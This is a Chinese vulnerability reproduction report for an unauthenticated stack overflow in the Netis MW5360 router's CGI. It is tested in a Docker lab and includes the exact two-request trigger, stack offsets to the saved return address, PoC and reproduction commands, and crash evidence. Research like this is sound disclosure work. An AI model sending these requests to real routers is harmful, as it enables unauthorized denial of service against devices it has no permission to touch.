# VULN-mw5360-24-stkof-loopgettbl-domainname —— Netis MW5360 V1.0.1.7563 skk_get.cgi domainName 栈缓冲区溢出（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，boa 对 `/cgi-bin/*.cgi` 一律 exec 它），函数 `loop_getTbl`
  （0x410f28，经 `getTblList` 0x411c54 调用）
- 类型：CWE-121 栈缓冲区溢出 —— `Base64encode` 把 `domainName` 这个 MIB 字段的 base64 编码结果
  无长度检查地写进 loop_getTbl 栈帧里 $fp+0x40 的 0x100 字节缓冲区；保存的 `$ra` 在 $fp+0x1cc，
  距缓冲区 0x18c = 396 字节
- 触发（两步，均未认证）：
  1. `POST /cgi-bin/skk_set.cgi`，表单 `ddns_set=add` + `domainName` = base64(300 个 `'A'`)
     → HTTP 200 `["SUCCESS"]`，把 300 字节存进 domainName 字段；
  2. `GET /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState` —— skk_get 打印全部
     getter，其中 getTblList → loop_getTbl 对该字段做 Base64encode，400 个 base64 字符写进
     0x100 缓冲区，覆盖保存的 `$ra`
- 可观察现象（对照 → 触发）：
  - 基线：`GET skk_get.cgi?...app=routerState` → HTTP 200，18879 字节完整 JSON，`login_flag=0`
  - 对照：`domainName=base64("abcdef")` → `["SUCCESS"]`；随后同一 GET 仍为 200 / 18879 字节，
    且含 `"domainName":"YWJjZGVm"`；`/var/log/boa.log` 无崩溃记录
  - 触发：`domainName=base64(300 个 'A')` → `["SUCCESS"]`；随后同一 GET 返回 HTTP 200 但
    body 被截断在 2588 字节（GUI 的 JSON 输出写到一半，CGI 中途 SIGSEGV），
    `/var/log/boa.log` 新增 `./skk_get.cgi(segv_handler+0x40)[0x4071d0]`（二进制自带
    segv_handler 捕获到 SIGSEGV）
  - `boa` 进程本身仍存活（`GET /login.html` → 200），死掉的只是该次 CGI 子进程
- 证据（本目录）：
  - `evidence/VULN-mw5360-24-stkof-loopgettbl-domainname.pcap` —— 106 帧真实抓包（sha256 见 `evidence/SHA256SUMS`）
  - `poc/vuln-mw5360-24-stkof-loopgettbl-domainname.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证即可触发、单次稳定崩掉 CGI 子进程）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（说明：只计“稳定崩溃”的 A:H；同一溢出越过保存的 `$ra`，未进一步验证代码执行，故不按 C/I
计分也不声称 RCE，见 §7。）

## 2. 前置条件与边界

- 不需要任何会话 Cookie：PoC 全程未带 `Cookie`，请求前用 `skk_get.cgi` 的 `routerState` 确认
  `login_flag=0`（未登录态）。
- 不需要非默认配置：容器出厂 MIB 即可。setter 走 `skk_set.cgi` 的公开表单字段 `ddns_set=add`
  加任意字段名 `domainName`（loop_setTbl 按名字查字段描述符，值做 base64 解码后写入 MIB），
  无需事先知道任何隐藏入口。
- 触发只需两个表单字段：`ddns_set=add` 与超长 `domainName`（base64 编码，解码后 ≥ 297 字节即
  越界到保存的 `$ra`）。
- 溢出点不在 setter，而在 getter：第一条 skk_set 请求本身返回 `["SUCCESS"]`（只存数据），
  第二条 skk_get 请求把 300 字节编码后溢出并崩溃。两条请求之间不需要任何状态保持。
- 崩溃后没有遗留锁文件：后续 skk_set.cgi 请求仍返回 `["SUCCESS"]`（与 VULN-mw5360-07 的
  `["LOCK"]` 不同），容器无需重建即可继续测。
- 未验证：真实设备上是否同样，以及该溢出能否变成可控执行流/RCE（见 §7）。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （`docker images` 自发现：按 tag `:1.0.1.7563` 取仓库名；镜像命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563.bin`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 host wrapper，实际执行
  未改动的 vendor `/bin/netis.cgi.mips`，MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2）
- 容器启动：`docker run -itdP --name mw5360_b64b_20 netis-mw5360:1.0.1.7563`，
  `docker port mw5360_b64b_20 80/tcp` 得宿主端口 56434
- 容器内观测（lab 特有）：需要 `docker exec mw5360_b64b_20 /hostbin/busybox sh -c "cat /var/log/boa.log"`
  读取 boa 日志里的 segv 记录；真实设备上这一条就是串口/日志里的同一行。PoC 通过
  `docker ps` 按端口反查容器名，属于 lab 辅助步，不代表真实设备需要它。
- 端口注意：宿主机上有本地应用占用部分 127.0.0.1 端口（本次 56430 被 QQMusic 监听），会让宿主
  curl 得到该应用自己的 404；复现时用 `lsof -nP -iTCP@127.0.0.1:$PORT -sTCP:LISTEN` 选
  一个未被本地进程占用的宿主端口（本次 56434 无占用，容器内 boa 返回 200）。

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) 本机 macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起一个全新容器（基线要求：boa.log 里没有 segv）
docker run -itdP --name mw5360_b64b_20 netis-mw5360:1.0.1.7563
PORT=$(docker port mw5360_b64b_20 80/tcp | sed 's/.*://')
# 等 /login.html 200

# 2) 手动跑 PoC（跑完容器处于崩溃后的状态：CGI 已死、boa 仍活）
python3 poc/vuln-mw5360-24-stkof-loopgettbl-domainname.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证 + 回写 MANIFEST
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-24-stkof-loopgettbl-domainname.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-24-stkof-loopgettbl-domainname \
    --iface lo0 --capture-port $PORT --max-secs 60 --update-manifest
```

注：手动跑过一次 PoC 的容器，`boa.log` 里已有 segv 行，第 3 步的基线检查会失败；复跑前请用
新容器（或者只跑第 3 步）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-24-stkof-loopgettbl-domainname.pcap`，106 帧，57828 字节
- sha256：`aabcf988917d64a6da8b013331b9009bd9c5bc7df5892a0b5c98463074c42b9c`
- 本次运行 nonce：`RV-459684b089b526ebe072fdee`（`X-Repro-Nonce` 头，PCAP 原始字节里可检索到，
  6 条请求各带一次，repro-verify 已校验）
- 逐流摘要（`tshark -r ... -d tcp.port==56434,http -Y http`）：
  - frame 5: `GET /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState` → frame 23: 200
    （基线，18879 字节，`login_flag=0`）
  - frame 32: `POST /cgi-bin/skk_set.cgi`（对照，Content-Length 32：`ddns_set=add&domainName=YWJjZGVm`）
    → frame 37: 200，body `["SUCCESS"]`
  - frame 45: `GET /cgi-bin/skk_get.cgi?...app=routerState`（对照）→ frame 65: 200，18879 字节，
    含 `"domainName":"YWJjZGVm"`
  - frame 75: `POST /cgi-bin/skk_set.cgi`（触发，Content-Length 424：`ddns_set=add&domainName=QUFB…`，
    400 个 base64 字符）→ frame 79: 200，body `["SUCCESS"]`
  - frame 87: `GET /cgi-bin/skk_get.cgi?...app=routerState`（触发）→ frame 91: 200，body 截断在
    2588 字节（发送到一半连接断）
  - frame 99: `GET /login.html` → frame 101: 200，5107 字节
  - 均从 127.0.0.1 临时端口发往 127.0.0.1:56434

### 5.2 关键响应 / 日志

PoC 在抓包 run（同 nonce）复跑时的输出：

```
[PASS] baseline: boa.log has no segv_handler line: segv_count=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie sent): HTTP 200 login_flag=0 bytes=18879
[PASS] control: ddns_set=add & domainName=base64('abcdef') -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: routerState dump contains "domainName":"YWJjZGVm" and keeps baseline size: HTTP 200 bytes=18879 (baseline 18879)
[PASS] control: short domainName adds no segv_handler to boa.log: segv_count 0->0
[PASS] trigger: ddns_set=add & domainName=base64(300 bytes) -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] trigger: routerState GET returns a truncated body (CGI dies mid-dump): HTTP 200 bytes=2588 (baseline 18879) tail='FVRkJRVUZCUVVGQlFVRkJRVUZCUVVGQlFVRkJRVUZCUVVGQlFVRkJRVUZC",'
[PASS] trigger: boa.log records skk_get.cgi segv_handler (SIGSEGV): segv_count 0->1 tail= 18:43:01 ----------[ddns_set=add]----------- | ./skk_get.cgi(segv_handler+0x40)[0x4071d0]
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
REPRO_VERDICT: PASS unauthenticated POST /cgi-bin/skk_set.cgi ddns_set=add&domainName=<base64 of 300 'A'> stored a 300-byte domainName; the next GET /cgi-bin/skk_get.cgi?app=routerState returned HTTP 200 truncated body 2588 bytes (baseline 18879), boa.log gained './skk_get.cgi(segv_handler+0x40)[0x4071d0]' (segv 0->1); control domainName=base64('abcdef') echoed back with no segv; login_flag=0
```

崩溃后容器内确认：`/var/log/boa.log` 末尾为 `./skk_get.cgi(segv_handler+0x40)[0x4071d0]`；
触发 GET 的响应在 2588 字节处被截断（结尾停在 base64 串中间）；`netis.cgi` 子进程已消失，
`boa` 仍在服务。

静态依据（`/bin/netis.cgi.mips`，基址 0x400000，符号来自 .dynsym）：

- getter 链：`skk_get`（0x413720）遍历 getter 描述表，表项 `0x403200` 的函数指针是
  `getTblList`（0x411c54，表 ID 0x4fb）。`getTblList`（帧 0x20）在 0x411c80 调
  `loop_getTbl`（0x410f28），`$a0`=0x43d5d8（字段描述符表），`$a1`=pMib（0x43b8e0），
  `$a2`=0（打印全部字段，含 `domainName` 字符串 0x426c98）。
- `loop_getTbl`（0x410f28）帧 0x1d0：
  - `sw $ra, 0x1cc($sp)` @0x410f2c、`sw $fp, 0x1c8($sp)` @0x410f30、`sw $s0, 0x1c4($sp)` @0x410f34，
    `move $fp, $sp` @0x410f38
  - `memset($fp+0x40, 0, 0x100)`：0x410f48 `addiu $v0,$fp,0x40`、0x410f4c `addiu $t8,$zero,0x100`、
    0x410f5c `jal 0x42a230`（memset）—— 0x100 字节栈缓冲区
  - 0x4116b8 `jal 0x429d90`（plt Base64encode）：`$a0`=`$fp+0x40`（0x4116a8），`$a1`=`$s0`
    （0x4116b0，= pMib + 字段描述符里的 offset），`$a2`=`$t8`（0x4116b4，= strlen(源)）
  - 0x4116d4 `jal 0x429ac0`（printf），格式串 0x425b30 = `"%s":"%s",`
  - 名字含 `password`（0x4269fc）/`Password`（0x426a08）/`wpaPsk`（0x426a14）/`wscPsk`（0x426a1c）
    的字段跳过 base64 路径；`domainName` 不匹配，走编码路径
- `0x1cc - 0x40 = 0x18c = 396` 字节：编码结果 ≥ 397 字符（源 ≥ 298 字节）就覆盖保存的 `$ra`
  （以及保存的 `$fp`、`$s0`）。300 字节源 → 400 个 base64 字符 + 结尾 NUL（0x4116a8 之后写
  `$fp+0x40`），越过 0x100 缓冲区 144 字节，`$ra` 被 base64 字符覆盖。
- `Base64encode` 在 libapmib.so 里（0x195b8，无长度检查、结尾写 NUL），netis.cgi 经 plt 0x429d90 调用。
- setter 链：`skk_set`（0x419790）→ `loop_set`（0x4193b4）遍历 `CGI_SET_FUNC_MAP`（0x43b2a0）；
  `ddns_set` 表项 w1 返回 0 → `setTblList`（0x41653c）→ `loop_setTbl`（0x41552c）按字段名查
  0x43d5d8 描述符并 base64 解码值写入 MIB，实测 300 字节被原样接受。
- 二进制自带 `segv_handler`（0x407190）捕获 SIGSEGV 后往 boa 日志打印
  `./skk_get.cgi(segv_handler+0x40)[0x4071d0]`，与实测日志一致。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 无请求 | boa.log 无 segv | segv_count=0 |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0`，完整 18879 字节 | `login_flag=0`，18879 字节 |
| 对照 set | `ddns_set=add&domainName=YWJjZGVm` | 200 `["SUCCESS"]` | 200 `["SUCCESS"]` |
| 对照 get | `GET skk_get.cgi?...routerState` | 含 `"domainName":"YWJjZGVm"`，18879 字节，无崩溃 | 200，18879 字节，含该字段，segv_count 仍 0 |
| 触发 set | `ddns_set=add&domainName`=base64(300 个 `'A'`) | 200 `["SUCCESS"]`（setter 不溢出） | 200 `["SUCCESS"]` |
| 触发 get | `GET skk_get.cgi?...routerState` | CGI 崩掉：200 但 body 截断 | 200，2588 字节截断 |
| 触发证据 | 读 `/var/log/boa.log` | 出现 skk_get 的 segv_handler 行 | `./skk_get.cgi(segv_handler+0x40)[0x4071d0]` |
| 服务存活 | `GET /login.html` | 200 | 200 |

判定：同时满足「对照不崩且字段回显 + 触发稳定 SIGSEGV（日志有 segv_handler 行）+ 响应截断」→
PASS（`repro-verify.sh` 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **RCE 未验证**：溢出覆盖保存的 `$ra`（被 base64 字符覆盖），足以稳定崩溃；但未构造可控跳转
  （需要知道栈/文本基址与可用 gadget，qemu-user 下栈地址随 ASLR 变）。“可控执行流”只到“可覆盖
  `$ra`”为止，未证实能执行任意代码，故 CVSS 只按 A:H 记 7.5。
- **未测真实设备**：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证；真机上的栈布局、
  NX/ASLR 与是否有看门狗重启未测。
- **未测认证态**：验证的是出厂默认 MIB、无 Cookie 的请求；设置管理员口令后 `skk_set.cgi` /
  `skk_get.cgi` 是否仍无需登录未验证。
- **阈值未逐字节标定**：已测 6 字节（base64 8 字符，不崩）和 300 字节（崩）；静态距离 396 字节
  （源 ≥ 298 字节）是推算值，未逐值二分。
- **同函数其它字段**：loop_getTbl 对所有字段走同一条 Base64encode 路径；除 `domainName` 外，
  其它可被 skk_set 写长值的字段（如 `deviceName` 实测 300 字节被接受，输出出现错位
  `"firstSetup":"66","model":"UFBQ…"` 的相邻字段污染，但不崩溃）未逐一确认其溢出后果，
  不纳入本条目。
- **setter 的其它字段/其它入口**：skk_set 之外是否有其它 CGI 写 domainName 未测。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py`（带符号注释的 MIPS32-LE 反汇编）与 `netis.cgi.dis`
- 同固件其他交付：`REPORT-VULN-mw5360-06-stkof-portfwcheck-ipaddr.md`（同 skk_set.cgi 分发链的
  另一处栈溢出），`REPORT-VULN-mw5360-07-stkof-quickset-ssid2g.md`（同一 skk_set 入口的
  Base64decode 溢出），`REPORT-VULN-mw5360-13-unauth-config-disclosure.md`（skk_get 全量泄露）
